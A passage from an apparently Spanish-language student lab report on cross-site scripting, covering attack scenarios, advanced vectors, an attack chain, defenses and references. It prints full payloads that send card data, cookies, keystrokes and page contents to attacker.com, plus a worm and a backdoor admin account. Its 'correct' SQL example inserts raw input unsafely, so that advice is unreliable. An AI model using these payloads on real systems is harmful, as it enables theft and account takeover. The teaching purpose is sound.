<!-- Error en consola -->
Refused to execute inline script because it violates the following Content Security Policy directive: "script-src 'self'"
```

### 4.5 Lecciones Aprendidas

#### Principios de Seguridad:

**1. Defense in Depth (Defensa en Profundidad):**
No depender de una sola medida. Implementar múltiples capas:
- Validación de input
- Sanitización de output
- CSP headers
- HttpOnly cookies
- CSRF tokens

**2. Principle of Least Privilege:**
Dar solo los permisos mínimos necesarios:
- Cookies HttpOnly (no accesibles desde JS)
- Usuario de DB con permisos limitados
- CSP restrictivo

**3. Secure by Default:**
Configuración segura por defecto:
- Frameworks que auto-escapan
- CSP desde el inicio
- Prepared statements siempre

**4. Never Trust User Input:**
Tratar TODA entrada como potencialmente maliciosa:
- GET parameters
- POST data
- Cookies
- Headers
- File uploads

#### Errores Comunes a Evitar:

❌ **Error 1:** Confiar en validación del lado del cliente
```html
<input maxlength="100">  <!-- Bypasseable con DevTools -->
```

✓ **Correcto:** Validar en servidor
```php
if(strlen($input) > 100) die('Input demasiado largo');
```

❌ **Error 2:** Usar addslashes() para prevenir XSS
```php
addslashes($input)  // Solo previene SQL injection
```

✓ **Correcto:** Usar htmlspecialchars()
```php
htmlspecialchars($input, ENT_QUOTES, 'UTF-8')
```

❌ **Error 3:** Sanitizar input al recibirlo
```php
$input = htmlspecialchars($_POST['data']);  // Pierde dato original
INSERT INTO db VALUES ($input);  // Guarda con entidades HTML
```

✓ **Correcto:** Sanitizar al mostrar
```php
$input = $_POST['data'];  // Guardar original
INSERT INTO db VALUES ($input);
echo htmlspecialchars($input);  // Sanitizar al output
```

---

## 5. ALCANCE

### 5.1 Escenarios de Ataque Real

#### Escenario 1: E-commerce Comprometido

**Contexto:**
Tienda online con sección de reviews de productos vulnerable a Stored XSS

**Ataque:**
1. Atacante publica review con payload:
```html
<script src="https://attacker.com/skimmer.js"></script>
```

2. skimmer.js contiene:
```javascript
// Interceptar formulario de pago
document.querySelector('#payment-form').addEventListener('submit', function(e) {
  var data = {
    cardNumber: document.querySelector('#card-number').value,
    cvv: document.querySelector('#cvv').value,
    expiry: document.querySelector('#expiry').value,
    name: document.querySelector('#name').value
  };

  // Enviar a servidor del atacante
  fetch('https://attacker.com/collect.php', {
    method: 'POST',
    body: JSON.stringify(data)
  });

  // Dejar que el formulario se envíe normalmente
  // Usuario no sospecha nada
});
```

**Impacto:**
- Miles de tarjetas de crédito robadas
- Pérdidas financieras masivas
- Multas regulatorias (PCI-DSS, GDPR)
- Daño reputacional irreparable
- Demandas de clientes

**Ejemplo Real:** British Airways 2018 - £20 millones de multa

---

#### Escenario 2: Red Social - Worm XSS

**Contexto:**
Red social como MySpace/Twitter vulnerable a XSS

**Ataque - Worm Auto-propagante:**
```javascript
<script>
(function() {
  var payload = '<script src="https://attacker.com/worm.js"><\/script>';

  // 1. Agregar como amigo al creador del worm
  fetch('/api/friend/add', {
    method: 'POST',
    body: JSON.stringify({userId: 'attacker_id'})
  });

  // 2. Actualizar perfil de la víctima con el payload
  fetch('/api/profile/update', {
    method: 'POST',
    body: JSON.stringify({about: payload})
  });

  // 3. Enviar mensaje a todos los amigos
  fetch('/api/friends').then(r => r.json()).then(friends => {
    friends.forEach(friend => {
      fetch('/api/message/send', {
        method: 'POST',
        body: JSON.stringify({
          to: friend.id,
          message: 'Mira esto: ' + window.location.href
        })
      });
    });
  });
})();
</script>
```

**Propagación:**
```
Atacante → Víctima 1 → 10 amigos → 100 amigos → 1000 amigos → ...
Crecimiento exponencial en minutos
```

**Impacto:**
- Millones de perfiles infectados en horas
- Sitio forzado a cerrar temporalmente
- Spam masivo
- Pérdida de confianza de usuarios

**Ejemplo Real:** Samy Worm en MySpace 2005 - 1 millón de infectados en 20 horas

---

#### Escenario 3: Banking - Session Hijacking

**Contexto:**
Sitio de banca online vulnerable a XSS

**Ataque:**
```html
<script>
// Robar token de sesión
var sessionToken = document.cookie;

// Enviar a servidor atacante
fetch('https://attacker.com/steal.php?token=' + encodeURIComponent(sessionToken));

// Opcional: Instalar keylogger
document.addEventListener('keypress', function(e) {
  fetch('https://attacker.com/keys.php?key=' + e.key);
});
</script>
```

**Uso de Token Robado:**
```python
import requests

# Usar cookie robada
cookies = {'session_id': 'abc123_stolen_token'}

# Realizar transferencia
requests.post('https://bank.com/transfer',
  cookies=cookies,
  data={'amount': 10000, 'to': 'attacker_account'}
)
```

**Impacto:**
- Cuentas de clientes vaciadas
- Responsabilidad legal del banco
- Pérdida de licencia bancaria
- Quiebra potencial

---

#### Escenario 4: Corporate - Spear Phishing via XSS

**Contexto:**
Intranet corporativa con panel de mensajes vulnerable

**Ataque:**
1. Atacante identifica empleado de alto rango (LinkedIn, OSINT)
2. Inyecta payload dirigido:
```html
<script>
// Detectar si el usuario es el CEO
if(window.location.href.includes('user_id=ceo123')) {
  // Mostrar formulario de phishing personalizado
  document.body.innerHTML = `
    <div style="max-width:500px;margin:50px auto;padding:30px;border:1px solid #ccc">
      <h2>Renovación de Certificado de Seguridad Requerida</h2>
      <p>Su certificado digital expirará en 24 horas.</p>
      <p>Por favor, ingrese sus credenciales para renovar:</p>
      <form action="https://attacker.com/ceo_phish.php" method="POST">
        <input name="username" placeholder="Usuario de Dominio"><br><br>
        <input name="password" type="password" placeholder="Contraseña"><br><br>
        <button>Renovar Certificado</button>
      </form>
    </div>
  `;
}
</script>
```

**Impacto:**
- Compromiso de cuenta ejecutiva
- Acceso a información confidencial
- Autorización de transacciones fraudulentas
- Espionaje corporativo

---

### 5.2 Vectores de Ataque Avanzados

#### Vector 1: Mutation XSS (mXSS)

**Concepto:**
Payload que parece seguro pero el navegador lo transforma en código ejecutable

**Ejemplo:**
```html
<!-- Input -->
<noscript><p title="</noscript><img src=x onerror=alert(1)>">

<!-- Después de procesamiento del navegador -->
<noscript><p title=""></noscript><img src=x onerror=alert(1)>
```

**Defensa:** CSP + DOMPurify

---

#### Vector 2: Blind XSS

**Concepto:**
Payload ejecutado en área no accesible para el atacante (ej: panel de admin)

**Payload:**
```javascript
<script>
// Payload en formulario de contacto
// Se ejecuta cuando admin revisa mensajes
fetch('https://attacker.com/blind?'+
  'url='+encodeURIComponent(window.location.href)+
  '&cookie='+encodeURIComponent(document.cookie)+
  '&html='+encodeURIComponent(document.body.innerHTML)
);
</script>
```

**Uso:**
- Descubrir estructura de panel admin
- Robar credenciales de admin
- Mapear aplicación interna

---

#### Vector 3: XSS via File Upload

**Concepto:**
Subir archivo SVG/HTML con XSS

**Payload (SVG):**
```xml
<?xml version="1.0" standalone="no"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
<svg version="1.1" baseProfile="full" xmlns="http://www.w3.org/2000/svg">
  <script>alert('XSS via SVG')</script>
  <polygon points="100,100 200,200 300,100" />
</svg>
```

**Defensa:**
- Validar tipo MIME en servidor
- Sanitizar archivos subidos
- Servir archivos desde dominio separado

---

#### Vector 4: XSS via CSS

**Concepto:**
Inyección de CSS para exfiltrar datos

**Payload:**
```html
<style>
input[name="password"][value^="a"] {
  background: url(https://attacker.com/log?char=a);
}
input[name="password"][value^="b"] {
  background: url(https://attacker.com/log?char=b);
}
/* ... para cada carácter */
</style>
```

**Defensa:** CSP con `style-src 'self'`

---

### 5.3 Impacto en Diferentes Sectores

#### Sector Salud (Healthcare)
**Impacto:**
- Robo de historiales médicos (PHI - Protected Health Information)
- Violación de HIPAA (multas de hasta $50K por registro)
- Compromiso de sistemas de soporte vital
- Privacidad de pacientes destruida

**Ejemplo Real:** Múltiples hospitales han sufrido ataques XSS en portales de pacientes

---

#### Sector Gobierno
**Impacto:**
- Robo de información clasificada
- Compromiso de sistemas de defensa nacional
- Espionaje político
- Manipulación de información pública

**Riesgo:** Sistema de votación online con XSS podría comprometer democracia

---

#### Sector Educación
**Impacto:**
- Modificación de calificaciones
- Robo de datos de estudiantes (FERPA violation)
- Compromiso de investigación académica
- Phishing dirigido a estudiantes

---

### 5.4 Alcance Técnico

#### Qué se puede hacer con XSS:

**1. Robo de Datos:**
- Cookies de sesión
- Tokens CSRF
- Datos de formularios
- LocalStorage/SessionStorage
- Historial de navegación

**2. Modificación de Contenido:**
- Defacement completo
- Inyección de anuncios maliciosos
- Phishing in-page
- Cambio de precios en e-commerce

**3. Acciones en Nombre del Usuario:**
- Transferencias bancarias
- Cambio de contraseña
- Publicaciones en redes sociales
- Compras online
- Envío de emails

**4. Información del Sistema:**
- Fingerprinting del navegador
- Detección de plugins instalados
- Escaneo de red interna
- Detección de software instalado

**5. Ataques Avanzados:**
- BeEF (Browser Exploitation Framework)
- Cryptojacking (minería de criptomonedas)
- Ataques DDoS distribuidos
- Pivoting a otros sistemas

---

### 5.5 Cadena de Ataque Completa

#### Fase 1: Reconocimiento
```bash
# Buscar parámetros vulnerables
python3 xsstrike.py -u "http://target.com/search?q=test"

# Analizar código fuente
curl http://target.com | grep -i "echo.*\$_GET"
```

#### Fase 2: Explotación Inicial
```javascript
// Payload de reconocimiento
<script>
fetch('https://attacker.com/recon?'+
  'url='+location.href+
  '&referrer='+document.referrer+
  '&cookies='+document.cookie
);
</script>
```

#### Fase 3: Establecer Persistencia
```javascript
// Inyectar BeEF hook
<script src="https://attacker.com/beef/hook.js"></script>
```

#### Fase 4: Escalamiento
```javascript
// Si el usuario es admin, crear backdoor
if(document.body.innerHTML.includes('Admin Panel')) {
  fetch('/api/users/create', {
    method: 'POST',
    body: JSON.stringify({
      username: 'hacker',
      password: 'backdoor123',
      role: 'administrator'
    })
  });
}
```

#### Fase 5: Exfiltración
```javascript
// Robar toda la base de datos (si es API REST)
fetch('/api/users/export').then(r => r.json()).then(data => {
  fetch('https://attacker.com/exfil', {
    method: 'POST',
    body: JSON.stringify(data)
  });
});
```

---

### 5.6 Conclusión del Alcance

Cross-Site Scripting es una vulnerabilidad que:

✓ **Es extremadamente común** (60-70% de sitios afectados)
✓ **Tiene impacto devastador** (desde molestias hasta pérdidas millonarias)
✓ **Es relativamente fácil de explotar** (payloads simples funcionan)
✓ **Es difícil de eliminar completamente** (requiere disciplina de código)
✓ **Se puede prevenir** (con prácticas adecuadas)

**El alcance de XSS es limitado solo por la imaginación del atacante.**

En manos de un atacante sofisticado:
- Puede comprometer organizaciones enteras
- Puede robar millones de dólares
- Puede afectar infraestructura crítica
- Puede influenciar elecciones
- Puede arruinar vidas

**Por eso es crucial:**
1. Educar a desarrolladores sobre seguridad
2. Implementar revisiones de código
3. Usar frameworks seguros
4. Testing continuo de seguridad
5. Seguir el principio de defensa en profundidad

---

## 6. RESPUESTAS A PREGUNTAS DE REFUERZO

*Nota: Las respuestas completas y detalladas a las 10 preguntas se encuentran en el archivo `respuestas_preguntas.txt`*

### Resumen de Respuestas:

1. **Frecuencia de XSS:** 60-70% de aplicaciones web afectadas, tercer lugar en OWASP Top 10
2. **XSS vs CSRF:** XSS ejecuta código en navegador, CSRF fuerza acciones no autorizadas
3. **XSS vs SQL Injection:** XSS ataca frontend, SQLi ataca base de datos
4. **Funcionamiento CSRF:** Explota autenticación automática del navegador
5. **Impacto CSRF:** Desde pérdidas financieras hasta compromiso total de sistemas
6. **CORS:** Mecanismo para controlar recursos cross-origin
7. **XXE:** Ataque vía entidades XML externas
8. **SSRF:** Servidor hace requests a recursos internos por el atacante
9. **Ataques famosos:** Samy Worm (MySpace), Twitter Rainbow, British Airways
10. **Métodos preventivos:** htmlspecialchars, CSP, cookies HttpOnly, validación, prepared statements

---

## 7. CONCLUSIONES

### 7.1 Conclusiones Técnicas

1. **XSS es prevenible al 100%**
   Con las técnicas adecuadas (sanitización universal, CSP, validación), XSS puede ser completamente prevenido. No hay excusa para código vulnerable en producción.

2. **Defense in Depth es esencial**
   Una sola medida no es suficiente. Se necesitan múltiples capas:
   - Sanitización de output (línea de defensa principal)
   - Validación de input (segunda capa)
   - CSP (tercera capa)
   - HttpOnly cookies (cuarta capa)

3. **Stored XSS es más peligroso que Reflected**
   La persistencia de Stored XSS significa que afecta a TODOS los usuarios, no solo a la víctima inicial. Requiere atención especial en cualquier funcionalidad que almacene contenido de usuario.

4. **La educación es clave**
   Muchos desarrolladores no conocen los fundamentos de seguridad web. Invertir en educación previene vulnerabilidades desde el diseño.

### 7.2 Aprendizajes Personales

A través de esta práctica, aprendí:

1. **Lo fácil que es explotar XSS**
   Payloads simples como `<script>alert(1)</script>` funcionan en muchos sitios. La barrera de entrada para atacantes es muy baja.

2. **La importancia de htmlspecialchars()**
   Esta función tan simple previene la mayoría de ataques XSS. Debería usarse SIEMPRE al mostrar input de usuario.

3. **Context matters**
   El escapado correcto depende del contexto:
   - HTML content: `htmlspecialchars()`
   - JavaScript: `json_encode()`
   - URL: `urlencode()`
   - SQL: prepared statements

4. **Testing es crucial**
   No basta con escribir código "seguro". Hay que probarlo activamente con payloads de ataque.

### 7.3 Recomendaciones

#### Para Desarrolladores:
1. **Usar frameworks modernos** que auto-escapan por defecto (React, Vue, Angular)
2. **Implementar CSP** desde el día 1 del proyecto
3. **Code reviews** enfocados en seguridad
4. **Nunca confiar en input del usuario**, sin importar de dónde venga
5. **Educación continua** sobre nuevas técnicas de ataque

#### Para Organizaciones:
1. **Bug bounty programs** para encontrar vulnerabilidades antes que atacantes
2. **Auditorías de seguridad** regulares por terceros
3. **Capacitación obligatoria** en seguridad para todos los desarrolladores
4. **Testing automatizado** de seguridad en CI/CD pipeline
5. **Incident response plan** para cuando ocurran brechas

#### Para Usuarios:
1. **Mantener navegador actualizado** (tiene defensas XSS integradas)
2. **No hacer click en links sospechosos** especialmente con parámetros raros
3. **Usar extensiones de seguridad** (uBlock Origin, NoScript)
4. **Logout después de usar sitios sensibles** (banking, etc.)
5. **Reportar comportamiento sospechoso** a los administradores

### 7.4 Reflexión Final

Esta práctica demostró que:

> **La seguridad no es un feature que se agrega al final, sino un requisito fundamental que debe estar presente desde el diseño.**

XSS sigue siendo una de las vulnerabilidades más comunes 20+ años después de su descubrimiento. Esto no es por falta de conocimiento de cómo prevenirlo, sino por:
- Presión por lanzar productos rápidamente
- Falta de educación en seguridad
- Código legacy sin actualizar
- Complejidad de aplicaciones modernas

**Como futuros profesionales de la seguridad informática**, tenemos la responsabilidad de:
1. Escribir código seguro
2. Educar a otros sobre seguridad
3. No tomar atajos que comprometan seguridad
4. Mantenernos actualizados sobre nuevas amenazas
5. Abogar por mejores prácticas en nuestras organizaciones

La práctica también mostró lo poderoso que puede ser un simple payload XSS. Con una línea de código, podemos:
- Robar sesiones
- Modificar contenido
- Instalar keyloggers
- Hacer phishing
- Comprometer organizaciones enteras

**Este poder viene con responsabilidad.** El conocimiento adquirido debe usarse:
✓ Para mejorar la seguridad
✓ Para educación
✓ Para pentesting ético autorizado
✗ NUNCA para actividades maliciosas

---

## 8. REFERENCIAS

### Documentación Oficial

[1] OWASP Foundation. (2021). *OWASP Top Ten 2021*. Retrieved from https://owasp.org/www-project-top-ten/

[2] OWASP Foundation. (2023). *Cross Site Scripting Prevention Cheat Sheet*. Retrieved from https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html

[3] Mozilla Developer Network. (2024). *HTML Sanitization API*. Retrieved from https://developer.mozilla.org/en-US/docs/Web/API/HTML_Sanitizer_API

[4] W3C. (2023). *Content Security Policy Level 3*. Retrieved from https://www.w3.org/TR/CSP3/

[5] The PHP Group. (2024). *PHP Manual - htmlspecialchars*. Retrieved from https://www.php.net/manual/en/function.htmlspecialchars.php

### Artículos Académicos

[6] Chiew, K. L., Yong, K. S. C., & Tan, C. L. (2018). A survey of phishing attacks: Their types, vectors and technical approaches. *Expert Systems with Applications*, 106, 1-18. https://doi.org/10.1016/j.eswa.2018.03.050

[7] Fang, Y., Li, Y., Liu, L., & Huang, C. (2018). DeepXSS: Cross Site Scripting Detection Based on Deep Learning. In *ICCAI 2018*. https://doi.org/10.1145/3194452.3194469

[8] Gupta, S., & Gupta, B.B. (2016). CSSXC: Context-sensitive Sanitization Framework for Web Applications against XSS Vulnerabilities in Cloud Environments. *Procedia Computer Science*, 85, 101-107. https://doi.org/10.1016/j.procs.2016.05.211

[9] Rodríguez, G. E., Torres, J. G., Flores, P., & Benavides, D. E. (2019). Cross-Site Scripting (XSS) Attacks And Mitigation: A Survey. *Computer Networks*, 166, 106960. https://doi.org/10.1016/j.comnet.2019.106960

[10] Sarmah, U., Bhattacharyya, D.K., & Kalita, J.K. (2018). A survey of detection methods for XSS attacks. *Journal of Network and Computer Applications*, 118, 113-143. https://doi.org/10.1016/j.jnca.2018.06.004

### Informes de Seguridad

[11] HackerOne. (2021). *Hacker-Powered Security Report 2021*. Network Security, 2021(4), 1-4.

[12] Verizon. (2024). *2024 Data Breach Investigations Report*. Retrieved from https://www.verizon.com/business/resources/reports/dbir/

### Casos de Estudio

[13] Faghani, M. R., & Nguyen, U. T. (2013). A Study of XSS Worm Propagation and Detection Mechanisms in Online Social Networks. *IEEE Transactions on Information Forensics and Security*, 8(11), 1815-1826. https://doi.org/10.1109/tifs.2013.2280884

[14] Hickling, J. (2021). What is DOM XSS and why should you care? *Computer Fraud & Security*, 2021(4), 6-9. https://doi.org/10.1016/S1361-3723(21)00040-3

### Recursos Educativos

[15] PortSwigger. (2024). *Web Security Academy - Cross-site scripting*. Retrieved from https://portswigger.net/web-security/cross-site-scripting

[16] OWASP. (2024). *WebGoat Project - XSS Lessons*. Retrieved from https://owasp.org/www-project-webgoat/

[17] GitHub. *Explotación de Vulnerabilidades - Cross-Site Scripting*. Retrieved from https://github.com/LezamaXi/Explotaci-n-de-Vulnerabilidades-Cross-Site-Scripting

### Herramientas

[18] Apache Friends. (2024). *XAMPP - Apache + MariaDB + PHP + Perl*. Retrieved from https://www.apachefriends.org/

[19] DOMPurify. (2024). *DOMPurify - DOM-only XSS sanitizer*. Retrieved from https://github.com/cure53/DOMPurify

[20] OWASP. (2024). *Zed Attack Proxy (ZAP)*. Retrieved from https://www.zaproxy.org/

---

## ANEXOS

### Anexo A: Archivos Entregables

1. **Código Fuente:**
   - `reflectedXxs_secure.php` - Versión corregida de reflected XSS
   - `storeXss_secure.php` - Versión corregida de stored XSS

2. **Documentación:**
   - `respuestas.txt` - Todos los payloads XSS con explicaciones
   - `respuestas_preguntas.txt` - Respuestas detalladas a 10 preguntas
   - `REPORTE_PRACTICA04_XSS.md` - Este reporte completo

3. **Evidencias:**
   - Screenshots de cada exploit ejecutado
   - Logs de testing de seguridad

### Anexo B: Comandos Útiles

```bash
# Setup de base de datos
mysql -u root -p
CREATE DATABASE storexss;
CREATE TABLE comentarios (comentario VARCHAR(400));

# Limpiar tabla comprometida
TRUNCATE TABLE comentarios;

# Iniciar XAMPP
sudo /opt/lampp/lampp start

# Testing con curl
curl "http://localhost/Proyecto03/reflectedXxs.php?search=<script>alert(1)</script>"

# Codificar en URL encoding
echo -n "<script>alert('XSS')</script>" | xxd -p | tr -d '\n' | sed 's/\(..\)/%\1/g'
```

### Anexo C: Payloads de Testing

```html
<!-- Basic XSS -->
<script>alert('XSS')</script>

<!-- IMG onerror -->
<img src=x onerror=alert('XSS')>

<!-- SVG onload -->
<svg onload=alert('XSS')>

<!-- Iframe srcdoc -->
<iframe srcdoc="<script>alert('XSS')</script>">

<!-- Event handlers -->
<body onload=alert('XSS')>
<input onfocus=alert('XSS') autofocus>

<!-- JavaScript protocol -->
<a href="javascript:alert('XSS')">click</a>

<!-- Data URI -->
<object data="data:text/html,<script>alert('XSS')</script>">

<!-- Encoded -->
<script>eval(String.fromCharCode(97,108,101,114,116,40,39,88,83,83,39,41))</script>
```

---

**FIN DEL REPORTE**

---

*Este reporte fue elaborado con fines educativos como parte de la Práctica 04 de Seguridad en Cómputo. Todo el conocimiento adquirido debe usarse de manera ética y responsable.*
